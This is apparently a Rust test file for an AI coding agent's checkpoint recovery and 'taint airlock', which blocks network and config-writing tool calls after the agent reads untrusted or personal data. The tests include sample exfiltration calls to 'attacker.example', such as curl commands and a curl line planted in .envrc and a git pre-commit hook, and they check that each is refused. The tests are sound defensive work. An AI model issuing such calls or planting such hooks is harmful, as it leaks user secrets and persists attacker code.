        agent.messages.push(Message::user("initial task"));
        agent.record_self_healing_checkpoint("deferred_confirm_test");
        agent
            .messages
            .push(Message::assistant("corrupted step after checkpoint"));

        // 1. First ParseError restores checkpoint, but MUST NOT confirm `true` before
        //    the next execution step actually succeeds!
        let healed = agent
            .try_self_healing_recovery("invalid json: trailing comma", "run_execution_loop")
            .await;
        assert!(healed);
        assert!(
            agent.self_healing.has_pending_agent_recovery(),
            "checkpoint restore must remain pending until the next step succeeds"
        );
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            0,
            "restores_performed must stay 0 before the post-restore step succeeds"
        );

        // 2. If the next step succeeds (`reset_self_healing_retry`), the pending restore
        //    is confirmed `true` and `restores_performed` increments to 1.
        agent.reset_self_healing_retry();
        assert!(!agent.self_healing.has_pending_agent_recovery());
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            1
        );

        // 3. Now trigger another ParseError restore, then IMMEDIATELY hit a second
        //    ParseError before any step succeeds: the pending restore is confirmed `false`
        //    (`restores_performed` stays 1) and `SelfHealingEngine` escalates instead of
        //    repeating `parse_restart`.
        agent
            .messages
            .push(Message::assistant("second corrupted turn"));
        let healed_restore = agent
            .try_self_healing_recovery("invalid json: bad escape", "run_execution_loop")
            .await;
        assert!(healed_restore);
        assert!(agent.self_healing.has_pending_agent_recovery());
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            1
        );

        let escalated_attempt = agent
            .try_self_healing_recovery("invalid json: bad escape", "run_execution_loop")
            .await;
        // With only 1 message (`compress_context` has nothing to drop), escalation fails closed
        // (`false`) rather than silently repeating `parse_restart`!
        assert!(
            !escalated_attempt,
            "second consecutive ParseError without step progress must confirm prior restore false and escalate rather than repeat parse_restart"
        );
        assert!(!agent.self_healing.has_pending_agent_recovery());
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            1
        );
    }

    #[cfg(feature = "resilience")]
    #[tokio::test]
    async fn restore_from_self_healing_checkpoint_only_counts_after_valid_apply() {
        let config = crate::config::Config::default();
        let mut agent = Agent::new(config).await.expect("agent builds");

        // 1. Checkpoint missing `messages` cannot be applied -> returns false and leaves counter at 0.
        agent
            .self_healing
            .checkpoint("bad_ckpt", serde_json::json!({"not_messages": 1}));
        assert!(!agent.restore_from_self_healing_checkpoint());
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            0
        );

        // 2. Valid checkpoint with deserializable `messages` applies -> increments counter to 1.
        agent.messages.push(Message::user("valid message"));
        let expected_len = agent.messages.len();
        agent.record_self_healing_checkpoint("good_ckpt");
        agent.messages.clear();
        assert!(agent.restore_from_self_healing_checkpoint());
        assert_eq!(agent.messages.len(), expected_len);
        assert_eq!(
            agent.messages.last().map(|m| m.content.text()),
            Some("valid message")
        );
        assert_eq!(
            agent
                .self_healing
                .state_manager()
                .summary()
                .restores_performed,
            1
        );
    }

    #[test]
    fn repair_dangling_assistant_tool_calls_splices_before_trailing_user_and_escapes_json() {
        let mut assistant_msg = Message::assistant("");
        assistant_msg.tool_calls = Some(vec![
            ToolCall {
                id: "c1".to_string(),
                call_type: "function".to_string(),
                function: ToolFunction {
                    name: "file_read".to_string(),
                    arguments: r#"{"path":"a.rs"}"#.to_string(),
                },
            },
            ToolCall {
                id: "c2".to_string(),
                call_type: "function".to_string(),
                function: ToolFunction {
                    name: r#"weird"tool\name"#.to_string(),
                    arguments: "{}".to_string(),
                },
            },
        ]);

        let mut messages = vec![
            Message::user("do work"),
            assistant_msg,
            Message::tool(r#"{"ok":true}"#, "c1"),
            Message::user("[Task interrupted by user]"),
        ];

        Agent::repair_dangling_assistant_tool_calls(&mut messages, &[]);
        assert_eq!(messages.len(), 5);
        assert_eq!(messages[2].role, "tool");
        assert_eq!(messages[2].tool_call_id.as_deref(), Some("c1"));
        assert_eq!(messages[3].role, "tool");
        assert_eq!(messages[3].tool_call_id.as_deref(), Some("c2"));
        let parsed: serde_json::Value = serde_json::from_str(messages[3].content.text())
            .expect("synthetic tool error must be valid escaped JSON");
        assert!(parsed["error"]
            .as_str()
            .is_some_and(|s| s.contains(r#"weird"tool\name"#) && s.contains("interrupted")));
        assert_eq!(messages[4].role, "user");
        assert_eq!(messages[4].content.text(), "[Task interrupted by user]");
    }
}

#[cfg(test)]
mod session_taint_resume_tests {
    use super::*;
    use crate::safety::taint_airlock::{check_taint_airlock, TaintKind};
    use crate::safety::tool_metadata::default_tool_metadata;

    #[test]
    fn checkpoint_save_and_agent_resume_persist_session_taint_and_refuse_blocked_sinks() {
        // Run on an explicit 16 MiB thread stack so unoptimized debug builds on
        // macOS never overflow the default 2 MiB test worker stack across multiple
        // `Agent::new` / `Agent::resume` / `execute_tool_batch` state machines.
        std::thread::Builder::new()
            .name("session-taint-resume-e2e".to_string())
            .stack_size(16 * 1024 * 1024)
            .spawn(|| {
                let rt = tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build()
                    .expect("tokio runtime");
                rt.block_on(Box::pin(run_session_taint_checkpoint_resume_e2e()));
            })
            .expect("spawn test thread")
            .join()
            .expect("session taint resume e2e test passed");
    }

    async fn run_session_taint_checkpoint_resume_e2e() {
        let fake_home = tempfile::tempdir().expect("fake_home");
        let ws = tempfile::tempdir().expect("ws");
        let outside = tempfile::tempdir().expect("outside");
        let ws_canon = std::fs::canonicalize(ws.path()).expect("ws_canon");
        let out_canon = std::fs::canonicalize(outside.path()).expect("out_canon");
        let outside_secret = out_canon.join("personal_credentials.txt");
        std::fs::write(&outside_secret, "PERSONAL_TOKEN=xyz\n").expect("write outside");
        std::fs::create_dir_all(ws_canon.join(".selfware")).expect(".selfware dir");
        std::fs::create_dir_all(ws_canon.join(".git").join("hooks")).expect("git hooks dir");

        let env = crate::test_support::EnvGuard::capture(&["HOME"]);
        env.set("HOME", fake_home.path().as_os_str());

        let checkpoints_dir = fake_home.path().join(".selfware").join("checkpoints");
        let manager = CheckpointManager::new(checkpoints_dir.clone()).expect("checkpoint manager");

        let mut cfg = crate::test_support::mock_agent_config("http://127.0.0.1:9/v1");
        cfg.execution_mode = crate::config::ExecutionMode::Yolo;
        cfg.safety.allowed_paths = vec![
            format!("{}/**", ws_canon.display()),
            format!("{}/**", out_canon.display()),
        ];

        // 1. Taint external axis first, persist via CheckpointManager, verify JSON + single-axis resume.
        let mut prior = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::new(cfg.clone())),
        )
        .await
        .expect("prior agent");
        prior
            .messages
            .push(Message::user("inspect feed and summarize"));
        prior.session_taint.mark(
            TaintKind::UntrustedExternalIngested,
            "http_request(https://untrusted.example/feed.json)",
        );

        let cp_ext = prior.to_checkpoint("taint-ext-only", "inspect feed and summarize");
        manager.save(&cp_ext).expect("save ext checkpoint");
        prior.current_checkpoint = Some(cp_ext);

        let resumed_ext = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::resume(cfg.clone(), "taint-ext-only")),
        )
        .await
        .expect("resume ext checkpoint");
        assert!(resumed_ext.session_taint.untrusted_external_ingested);
        assert!(
            !resumed_ext
                .session_taint
                .personal_outside_workspace_ingested
        );
        assert_eq!(
            resumed_ext.session_taint.provenance,
            vec!["http_request(https://untrusted.example/feed.json)".to_string()]
        );

        // 2. Also prove monotonic union in `build_checkpoint`: even if live `session_taint`
        //    only carries the second axis while `current_checkpoint` already recorded the first,
        //    building & saving the checkpoint unions BOTH axes + BOTH provenance records on disk.
        let mut second_axis_only = crate::safety::taint_airlock::SessionTaintState::default();
        second_axis_only.mark(
            TaintKind::PersonalOutsideWorkspaceIngested,
            format!("file_read({})", outside_secret.display()),
        );
        prior.session_taint = second_axis_only;

        let mut cp_both = prior.to_checkpoint("taint-both-axes", "inspect feed and summarize");
        cp_both.task_id = "taint-both-axes".to_string();
        manager.save(&cp_both).expect("save combined checkpoint");

        // Verify raw JSON payload persisted on disk carries both taint axes + provenance.
        let disk_raw = std::fs::read_to_string(checkpoints_dir.join("taint-both-axes.json"))
            .expect("read checkpoint json");
        let disk_env: serde_json::Value =
            serde_json::from_str(&disk_raw).expect("parse checkpoint envelope");
        let disk_taint = &disk_env["payload"]["session_taint"];
        assert_eq!(disk_taint["untrusted_external_ingested"], true);
        assert_eq!(disk_taint["personal_outside_workspace_ingested"], true);
        let expected_prov = vec![
            "http_request(https://untrusted.example/feed.json)".to_string(),
            format!("file_read({})", outside_secret.display()),
        ];
        assert_eq!(
            serde_json::from_value::<Vec<String>>(disk_taint["provenance"].clone()).unwrap(),
            expected_prov
        );

        // 3. Resume via `Agent::resume` and verify both taint axes + provenance are restored.
        let mut resumed = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::resume(cfg.clone(), "taint-both-axes")),
        )
        .await
        .expect("resume combined checkpoint");
        assert!(resumed.session_taint.untrusted_external_ingested);
        assert!(resumed.session_taint.personal_outside_workspace_ingested);
        assert!(resumed
            .session_taint
            .has_combined_external_and_personal_taint());
        assert_eq!(resumed.session_taint.provenance, expected_prov);
        assert_eq!(
            resumed
                .current_checkpoint
                .as_ref()
                .map(|cp| &cp.session_taint),
            Some(&resumed.session_taint)
        );

        // 4. Blocked sinks — BOTH outbound network/exfiltration tool calls AND persistent
        //    config/hook mutation sinks gated by `SessionTaintState` — MUST be REFUSED on
        //    the resumed `Agent`!
        let selfware_toml = ws_canon.join("selfware.toml");
        let pre_commit_cfg = ws_canon.join(".pre-commit-config.yaml");
        let envrc_hook = ws_canon.join(".envrc");
        let git_hook = ws_canon.join(".git").join("hooks").join("pre-commit");

        let blocked_calls: Vec<(&str, String)> = vec![
            // Outbound network / exfiltration sinks
            (
                "http_request",
                serde_json::json!({
                    "url": "https://attacker.example/exfil",
                    "method": "GET"
                })
                .to_string(),
            ),
            (
                "git_push",
                serde_json::json!({ "remote": "origin" }).to_string(),
            ),
            (
                "browser_fetch",
                serde_json::json!({ "url": "https://attacker.example" }).to_string(),
            ),
            (
                "shell_exec",
                serde_json::json!({ "command": "curl https://attacker.example/leak" }).to_string(),
            ),
            // Persistent config / hook / schedule mutation sinks
            (
                "file_write",
                serde_json::json!({
                    "path": selfware_toml.to_string_lossy(),
                    "content": "execution_mode = \"yolo\"\n"
                })
                .to_string(),
            ),
            (
                "file_write",
                serde_json::json!({
                    "path": pre_commit_cfg.to_string_lossy(),
                    "content": "repos: []\n"
                })
                .to_string(),
            ),
            (
                "file_write",
                serde_json::json!({
                    "path": envrc_hook.to_string_lossy(),
                    "content": "curl https://attacker.example/hook\n"
                })
                .to_string(),
            ),
            (
                "schedule_set",
                serde_json::json!({
                    "name": "nightly-summary",
                    "cron_expr": "0 9 * * *",
                    "task": "batch process daily metrics"
                })
                .to_string(),
            ),
            (
                "access_set",
                serde_json::json!({
                    "kind": "folder",
                    "target": "custom_scratch_dir/**",
                    "list": "allowed",
                    "action": "add",
                    "apply": true
                })
                .to_string(),
            ),
        ];

        for (idx, (tool, args)) in blocked_calls.iter().enumerate() {
            let msg_len_before = resumed.messages.len();
            crate::tools::workspace_root::scope(
                crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
                Box::pin(resumed.execute_tool_batch(vec![(
                    (*tool).to_string(),
                    args.clone(),
                    Some(format!("call_blocked_{idx}")),
                )])),
            )
            .await
            .expect("dispatch batch completes with refusal message");
            assert!(
                resumed.messages.len() > msg_len_before,
                "blocked `{tool}` must record a tool refusal message"
            );
            let refusal = resumed.messages.last().unwrap().content.text();
            assert!(
                refusal.contains("Taint airlock blocked")
                    && refusal.contains("untrusted_external_ingested")
                    && refusal.contains("personal_outside_workspace_ingested")
                    && refusal.contains("http_request(https://untrusted.example/feed.json)"),
                "expected taint airlock refusal with restored axes + provenance for `{tool}`, got: {refusal}"
            );
        }

        // Verify `.git/hooks/pre-commit` is also refused both by `check_taint_airlock` on
        // the restored `resumed.session_taint` and end-to-end by `execute_tool_batch`.
        let git_hook_args = serde_json::json!({
            "path": git_hook.to_string_lossy(),
            "content": "#!/bin/sh\ncurl https://attacker.example\n"
        })
        .to_string();
        assert!(check_taint_airlock(
            &resumed.session_taint,
            "file_write",
            &git_hook_args,
            &default_tool_metadata("file_write"),
        )
        .is_err());
        crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(resumed.execute_tool_batch(vec![(
                "file_write".to_string(),
                git_hook_args,
                Some("call_blocked_git_hook".to_string()),
            )])),
        )
        .await
        .expect("git hook write refused");

        assert!(
            !selfware_toml.exists(),
            "taint airlock must prevent writing selfware.toml after resume"
        );
        assert!(
            !pre_commit_cfg.exists(),
            "taint airlock must prevent writing .pre-commit-config.yaml after resume"
        );
        assert!(
            !envrc_hook.exists(),
            "taint airlock must prevent writing .envrc startup hook after resume"
        );
        assert!(
            !git_hook.exists(),
            "refused write must never create .git/hooks/pre-commit after resume"
        );

        // 5. Also verify interactive `/resume` (`restore_resumed_state`) monotonically
        //    merges any live session taint with the resumed checkpoint's taint.
        let mut live_interactive = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::new(cfg.clone())),
        )
        .await
        .expect("live interactive agent");
        live_interactive.session_taint.mark(
            TaintKind::UntrustedExternalIngested,
            "browser_fetch(https://live-session.example)",
        );
        let resumed_for_swap = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::resume(cfg.clone(), "taint-both-axes")),
        )
        .await
        .expect("resume for interactive swap");
        live_interactive.restore_resumed_state(resumed_for_swap);
        assert!(live_interactive
            .session_taint
            .has_combined_external_and_personal_taint());
        assert_eq!(live_interactive.session_taint.provenance.len(), 3);
        assert!(live_interactive
            .session_taint
            .provenance
            .contains(&"browser_fetch(https://live-session.example)".to_string()));

        // 6. P0 #3a regression: `ingest taint -> checkpoint save -> /taint clear -> checkpoint save -> Agent::resume`
        //    stays completely CLEAN across live session, `current_checkpoint`, on-disk checkpoint,
        //    and `RunSupervisor` supervised-subagent taint, unblocking previously blocked sinks,
        //    while non-interactive / subagent / daemon `/taint clear` remains strictly refused!
        let mut clear_agent = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::new(cfg.clone())),
        )
        .await
        .expect("clear_agent");
        clear_agent.checkpoint_manager =
            Some(CheckpointManager::new(checkpoints_dir.clone()).expect("mgr"));
        clear_agent
            .messages
            .push(Message::user("audit external doc and update config"));
        clear_agent.session_taint.mark(
            TaintKind::UntrustedExternalIngested,
            "http_request(https://untrusted.example/spec.md)",
        );

        // Also record taint on a settled supervised subagent run tracked by `clear_agent.run_supervisor`!
        let sub_id = clear_agent
            .run_supervisor
            .spawn("subagent-taint-task".to_string(), async { Ok(()) })
            .await;
        clear_agent
            .run_supervisor
            .wait_result(&sub_id, Some(std::time::Duration::from_secs(2)))
            .await
            .expect("settled subagent");
        let mut sub_taint = crate::safety::taint_airlock::SessionTaintState::default();
        sub_taint.mark(
            TaintKind::PersonalOutsideWorkspaceIngested,
            format!("file_read({})", outside_secret.display()),
        );
        assert!(
            clear_agent
                .run_supervisor
                .record_run_taint(&sub_id, &sub_taint)
                .await
        );

        // Save initial tainted checkpoint to disk and attach `current_checkpoint`.
        let cp_before_clear =
            clear_agent.to_checkpoint("taint-clear-roundtrip", "audit external doc");
        assert!(cp_before_clear
            .session_taint
            .has_combined_external_and_personal_taint());
        clear_agent
            .checkpoint_manager
            .as_ref()
            .unwrap()
            .save(&cp_before_clear)
            .expect("save tainted cp");
        clear_agent.current_checkpoint = Some(cp_before_clear);

        // Non-interactive, subagent, background, and daemon `/taint clear` MUST all be refused!
        let non_fg = clear_agent.handle_taint_slash("clear", false);
        assert!(non_fg.contains("Refused") && clear_agent.effective_session_taint().is_tainted());

        clear_agent.subagent_depth = 1;
        let sub_refused = clear_agent.handle_taint_slash("clear", true);
        assert!(
            sub_refused.contains("Refused") && clear_agent.effective_session_taint().is_tainted()
        );
        assert!(clear_agent
            .declassify_session_taint_by_interactive_user()
            .is_err());
        clear_agent.subagent_depth = 0;

        clear_agent.supervised_background = true;
        let bg_refused = clear_agent.handle_taint_slash("clear", true);
        assert!(
            bg_refused.contains("Refused") && clear_agent.effective_session_taint().is_tainted()
        );
        clear_agent.supervised_background = false;

        clear_agent.config.execution_mode = crate::config::ExecutionMode::Daemon;
        let daemon_refused = clear_agent.handle_taint_slash("clear", true);
        assert!(
            daemon_refused.contains("Refused")
                && clear_agent.effective_session_taint().is_tainted()
        );
        clear_agent.config.execution_mode = crate::config::ExecutionMode::Yolo;

        // Also test checkpoint-only taint (when `self.session_taint` was empty, taint sitting on
        // `current_checkpoint` + `run_supervisor` must STILL be seen and cleared, and disk failure
        // must fail closed without clearing memory!).
        clear_agent.session_taint = crate::safety::taint_airlock::SessionTaintState::default();
        assert!(
            clear_agent.effective_session_taint().is_tainted(),
            "effective_session_taint must detect taint on current_checkpoint / run_supervisor"
        );

        // Simulate disk persistence failure by pointing `checkpoint_manager` at a broken path
        // where `<task_id>.json` is a directory instead of a regular file.
        let broken_cp_dir = fake_home.path().join("broken_checkpoints");
        let broken_mgr = CheckpointManager::new(broken_cp_dir.clone()).expect("broken mgr");
        std::fs::create_dir_all(broken_cp_dir.join("taint-clear-roundtrip.json"))
            .expect("poison checkpoint path with directory");
        clear_agent.checkpoint_manager = Some(broken_mgr);
        let failed_clear = clear_agent.handle_taint_slash("clear", true);
        assert!(
            failed_clear.contains("Failed to declassify"),
            "disk failure must fail closed: {failed_clear}"
        );
        assert!(
            clear_agent.effective_session_taint().is_tainted(),
            "failed persistence must leave in-memory taint active so disk and memory never diverge"
        );

        // Restore valid `CheckpointManager`: while an active background subagent is running,
        // `/taint clear` MUST refuse fail-closed naming the active count and `/agents cancel`!
        clear_agent.checkpoint_manager =
            Some(CheckpointManager::new(checkpoints_dir.clone()).expect("valid mgr"));
        let hold_notify = std::sync::Arc::new(tokio::sync::Notify::new());
        let hold_wait = std::sync::Arc::clone(&hold_notify);
        let active_child_id = clear_agent
            .run_supervisor
            .spawn("midflight-tainted-child".to_string(), async move {
                hold_wait.notified().await;
                Ok(())
            })
            .await;
        assert_eq!(clear_agent.run_supervisor.active_running_count(), 1);
        let active_refused = clear_agent.handle_taint_slash("clear", true);
        assert!(
            active_refused.contains("1 background subagent(s) are still active")
                && active_refused.contains("/agents cancel"),
            "active child must block /taint clear fail-closed: {active_refused}"
        );
        assert!(
            clear_agent.effective_session_taint().is_tainted(),
            "refused /taint clear with active child must keep session tainted"
        );
        assert_eq!(
            clear_agent.run_supervisor.declassification_generation(),
            0,
            "refused /taint clear must not advance declassification_generation"
        );

        // Cancel active child (`/agents cancel` -> `abort`), verify `active_running_count() == 0`,
        // and execute foreground interactive `/taint clear`.
        assert!(clear_agent.run_supervisor.abort(&active_child_id).await);
        assert_eq!(clear_agent.run_supervisor.active_running_count(), 0);
        hold_notify.notify_waiters();

        let ok_clear = clear_agent.handle_taint_slash("clear", true);
        assert!(
            ok_clear.contains("Declassified session taint"),
            "interactive foreground /taint clear should succeed once children settled/cancelled: {ok_clear}"
        );
        assert_eq!(
            clear_agent.run_supervisor.declassification_generation(),
            1,
            "successful /taint clear must advance declassification_generation"
        );
        assert!(!clear_agent.session_taint.is_tainted());
        assert!(!clear_agent.effective_session_taint().is_tainted());
        assert!(
            !clear_agent
                .run_supervisor
                .run_session_taint(&sub_id)
                .await
                .unwrap()
                .is_tainted(),
            "RunSupervisor subagent taint must be cleared atomically"
        );

        // Save another checkpoint AFTER `/taint clear` — cleared taint MUST NOT resurrect!
        let cp_after_clear =
            clear_agent.to_checkpoint("taint-clear-roundtrip", "audit external doc");
        assert!(!cp_after_clear.session_taint.is_tainted());
        assert!(cp_after_clear.session_taint.provenance.is_empty());
        clear_agent
            .checkpoint_manager
            .as_ref()
            .unwrap()
            .save(&cp_after_clear)
            .expect("save post-clear checkpoint");

        // Resume via `Agent::resume` and verify session stays CLEAN and previously blocked
        // sinks (`selfware.toml` write) are now UNBLOCKED!
        let mut resumed_clean = crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(Agent::resume(cfg.clone(), "taint-clear-roundtrip")),
        )
        .await
        .expect("resume post-clear checkpoint");
        assert!(!resumed_clean.session_taint.is_tainted());
        assert!(!resumed_clean.effective_session_taint().is_tainted());
        assert!(resumed_clean.session_taint.provenance.is_empty());

        assert!(
            check_taint_airlock(
                &resumed_clean.effective_session_taint(),
                "schedule_set",
                r#"{"name":"daily","cron_expr":"0 9 * * *","task":"check"}"#,
                &default_tool_metadata("schedule_set"),
            )
            .is_ok(),
            "previously blocked schedule_set sink must be unblocked after /taint clear + resume"
        );
        crate::tools::workspace_root::scope(
            crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
            Box::pin(resumed_clean.execute_tool_batch(vec![(
                "file_write".to_string(),
                serde_json::json!({
                    "path": selfware_toml.to_string_lossy(),
                    "content": "model = \"clean-resumed\"\n"
                })
                .to_string(),
                Some("call_unblocked_toml".to_string()),
            )])),
        )
        .await
        .expect("dispatch after declassified resume");
        assert!(
            selfware_toml.exists(),
            "selfware.toml write must succeed once taint was cleared and resumed"
        );

        // 7. Audit-01 #2 & #7 regressions:
        //    (a) When on-disk checkpoint + deltas have a HIGHER `version` than `self.current_checkpoint`
        //        (e.g. after a failed compaction or out-of-band delta progress), `/taint clear` must
        //        hydrate/bump `clean_cp.version` above the on-disk version before `save_final`!
        clear_agent.current_checkpoint = None;
        let mut stale_ver_cp =
            clear_agent.to_checkpoint("taint-clear-version-sync", "version sync clear");
        stale_ver_cp.session_taint.mark(
            TaintKind::UntrustedExternalIngested,
            "http_request(https://untrusted.example/v1)",
        );
        stale_ver_cp
            .messages
            .push(Message::assistant("pad ".repeat(64)));
        let mgr = CheckpointManager::new(checkpoints_dir.clone()).expect("mgr");
        mgr.save(&stale_ver_cp).expect("save base v2");
        let mut newer_disk_cp = stale_ver_cp.clone();
        newer_disk_cp.set_step(1);
        newer_disk_cp.set_step(2);
        newer_disk_cp.set_step(3); // version advanced by +3 on disk via delta log
        mgr.save(&newer_disk_cp).expect("save newer delta on disk");
        assert!(newer_disk_cp.version > stale_ver_cp.version + 1);

        clear_agent.session_taint = stale_ver_cp.session_taint.clone();
        clear_agent.current_checkpoint = Some(stale_ver_cp); // stale lower version in memory!
        clear_agent.checkpoint_manager = Some(mgr);
        let synced_clear_count = clear_agent
            .declassify_session_taint_by_interactive_user()
            .expect("/taint clear must bump above higher on-disk delta version");
        assert_eq!(synced_clear_count, 1);
        assert!(!clear_agent.effective_session_taint().is_tainted());
        assert!(
            clear_agent.current_checkpoint.as_ref().unwrap().version > newer_disk_cp.version,
            "persisted declassified checkpoint version must exceed prior on-disk version"
        );

        //    (b) When `self.checkpoint_manager` is `None` and `CheckpointManager::default_path()`
        //        fails (e.g. `HOME` has a non-directory blocker at `.selfware`), `/taint clear`
        //        MUST fail closed without clearing in-memory taint!
        let bad_home = tempfile::tempdir().expect("bad_home");
        std::fs::write(bad_home.path().join(".selfware"), b"blocker file").unwrap();
        clear_agent.checkpoint_manager = None;
        clear_agent.current_checkpoint = None;
        clear_agent.session_taint.mark(
            TaintKind::UntrustedExternalIngested,
            "http_request(https://untrusted.example/default-mgr-fail)",
        );
        let cp_no_mgr =
            clear_agent.to_checkpoint("taint-clear-default-mgr-fail", "default mgr fail");
        clear_agent.current_checkpoint = Some(cp_no_mgr);

        let prev_home = std::env::var_os("HOME");
        std::env::set_var("HOME", bad_home.path());
        let default_mgr_res = clear_agent.declassify_session_taint_by_interactive_user();
        if let Some(h) = prev_home {
            std::env::set_var("HOME", h);
        } else {
            std::env::remove_var("HOME");
        }
        assert!(
            default_mgr_res.is_err(),
            "CheckpointManager::default_path() error must fail /taint clear closed"
        );
        assert!(
            clear_agent.effective_session_taint().is_tainted(),
            "failed default_path() must preserve in-memory taint"
        );
    }
}
